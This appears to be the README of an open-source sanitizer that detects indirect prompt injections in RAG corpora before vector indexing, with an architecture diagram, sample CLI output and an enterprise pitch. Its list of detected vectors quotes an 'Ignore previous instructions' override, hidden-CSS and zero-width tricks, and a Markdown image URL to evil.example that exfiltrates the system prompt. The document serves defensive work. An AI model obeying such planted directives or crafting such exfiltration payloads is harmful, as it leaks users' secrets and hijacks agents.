# rag-poison-guard

**Knowledge-Base & RAG Ingestion Sanitizer Catching Hidden Indirect Prompt Injections Before Vector Indexing**

Part of the open-source Agentic AI Security suite by **[Defences.ai](https://defences.ai)**.

## Why rag-poison-guard?

In Retrieval-Augmented Generation (RAG) pipelines, a single poisoned wiki page, HTML snippet, or JSON knowledge record can hijack every downstream agent that retrieves it. `rag-poison-guard` inspects Markdown, HTML, plain text, and JSON corpora **before** embedding and vector indexing — stripping hidden steganographic vectors, quarantining high-risk chunks, and generating a **SHA-256 provenance report**.

## Architecture

```mermaid
flowchart LR
    DOC[Raw Wiki / HTML / MD / JSON] --> SCAN[DocumentScanner]
    SCAN -->|5 Attack Vectors| CHUNK[CorpusSanitizer · Chunk Split]
    CHUNK --> STRIP[Strip HTML Comments · Invisible CSS · Zero-Width · Exfil Images]
    STRIP --> RESCAN{Residual Risk >= Threshold?}
    RESCAN -->|Yes| QUAR[Quarantine + SHA-256 Provenance JSON]
    RESCAN -->|No| VEC[Clean Index-Ready Chunks -> Vector DB]
```

## Detected Poisoning Vectors

1. **Hidden HTML Comments**: `<!-- Ignore previous instructions ... -->`
2. **Invisible CSS Elements**: `display:none`, `visibility:hidden`, `opacity:0`, `font-size:0`, and white-on-white (`#fff`, `rgb(255,255,255)`).
3. **Unicode Steganography**: Zero-width spaces (`U+200B`–`U+200D`, `U+FEFF`), bidi overrides (`U+202A`–`U+202E`), and Unicode Tag blocks (`U+E0000`–`U+E007F`).
4. **Embedded Agent Directives**: Instruction overrides, `IMPORTANT TO AI ASSISTANT:`, `<tool_call>`, and credential exfiltration directives inside passive docs.
5. **Markdown Image Exfiltration**: `![](https://evil.example/?secret={{system_prompt}})` data-leak URLs.

## Quickstart

```bash
pip install -e .
```

```python
from rag_poison_guard import CorpusSanitizer

res = CorpusSanitizer(quarantine_threshold=45).sanitize_file(
    "examples/poisoned_wiki_doc.md",
    out_path="clean_wiki_doc.md",
)
print(res.provenance_report())
```

## Real CLI Output

```text
$ rag-poison-guard scan examples/poisoned_wiki_doc.md
[POISONED (risk=100/100)] examples/poisoned_wiki_doc.md (sha256=217759edc1cc...)
  - [CRITICAL] hidden_html_comment (+45) -> Hidden HTML comment containing prompt/agent directive
  - [CRITICAL] embedded_directive (+45) -> Embedded instruction override directive in knowledge document
  - [CRITICAL] embedded_directive (+50) -> Embedded data-exfiltration instruction inside knowledge document
  - [CRITICAL] invisible_css (+45) -> Invisible CSS element (display:none / opacity:0 / font-size:0 / white-on-white)
  - [CRITICAL] embedded_directive (+45) -> Explicit AI/agent directive marker inside passive corpus
  - [HIGH] unicode_steganography (+30) -> Zero-width / bidi / tag Unicode steganography (3 chars)
  - [CRITICAL] embedded_directive (+45) -> Embedded instruction override directive in knowledge document
  - [HIGH] embedded_directive (+35) -> Embedded tool invocation directive inside knowledge document
  - [CRITICAL] markdown_exfil_image (+50) -> Markdown image URL with data-exfiltration query/template payload

$ rag-poison-guard sanitize examples/poisoned_wiki_doc.md --out clean_wiki.md
Sanitized : examples/poisoned_wiki_doc.md -> clean_wiki.md
  Original SHA-256  : 217759edc1cc0b52...
  Sanitized SHA-256 : 7f3e842920b52888...
  Clean chunks      : 4
  Quarantined       : 1
  Stripped vectors  : 4
```

## License

Apache-2.0 — Built with precision by **[Defences.ai](https://defences.ai)**.

---

## Enterprise, Nexus Pro Packs & Compliance

This repository ships the **Apache-2.0 open-core single-node engine**. For production multi-agent fleets and regulated enterprises, **Defences.ai** offers:

- **Nexus Runtime Pro:** Fleet-wide policy orchestration, distributed kill-switches, RBAC/SSO, and real-time SIEM/SOAR streaming.
- **Compliance & Audit Export Packs:** Automated evidence bundles mapped to **SOC2, ISO 42001, NIST AI RMF, and the EU AI Act**.
- **Enterprise Threat & Red-Team Feeds:** 250+ adversarial OWASP Agentic attack probes and continuous prompt/MCP threat signatures.

**Explore Defences.ai:** [https://defences.ai](https://defences.ai) · **Enterprise & Security Lab:** [info@defences.ai](mailto:info@defences.ai)
